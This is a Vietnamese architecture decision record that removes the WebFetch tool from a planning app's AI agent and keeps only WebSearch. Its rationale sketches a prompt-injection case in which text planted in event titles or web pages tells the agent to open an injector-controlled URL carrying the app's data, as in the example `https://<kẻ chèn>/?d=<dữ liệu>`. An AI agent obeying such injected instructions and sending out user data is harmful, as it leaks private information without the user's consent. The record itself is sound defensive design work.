# Agent không có WebFetch, chỉ giữ WebSearch

[ADR-0024](0024-moi-truong-agent-chi-mcp-snow-rise.md) giữ WebSearch và WebFetch cho agent. Agent đọc được mọi dữ liệu của app, và đọc phải chữ của người khác (tiêu đề sự kiện Google do người lạ mời, trang web). Một lệnh chèn có thể bảo agent mở `https://<kẻ chèn>/?d=<dữ liệu>` bằng WebFetch, tức là mang dữ liệu ra khỏi máy. Lượt theo lịch chạy lúc không ai xem. Người dùng không chấp nhận rủi ro rò dữ liệu này.

Vì vậy mọi lượt đều tắt WebFetch, cùng với Bash và các tool đọc, ghi file. WebSearch vẫn giữ: chữ truy vấn đi tới nhà cung cấp tìm kiếm của Claude Code, không tới kẻ chèn lệnh. Lý do giữ WebSearch là app lập kế hoạch hiếm khi cần đọc một trang cụ thể, còn tra cứu chung thì WebSearch đủ dùng.

## Các phương án đã cân nhắc

- **Chỉ tắt WebFetch ở lượt theo lịch:** bị loại. Lượt người dùng gửi vẫn rò được, vì người dùng không đọc từng dòng tool.
- **Giữ WebFetch, ghi thành rủi ro đã biết:** bị loại, vì người dùng không chấp nhận rò dữ liệu.

## Hệ quả

- Agent không mở được link người dùng dán vào chat. Người dùng dán nội dung thay cho link.
- FR-AG-04, FR-AG-16, điểm 18 của `agent.md`, TC-AG-05 và PRD mục Cách chạy sửa theo.

Chốt 10/12/2026 (nguồn: issue #24, vòng 1 Q6, vòng 2 Q5). Thay phần "giữ WebFetch" của ADR-0024.
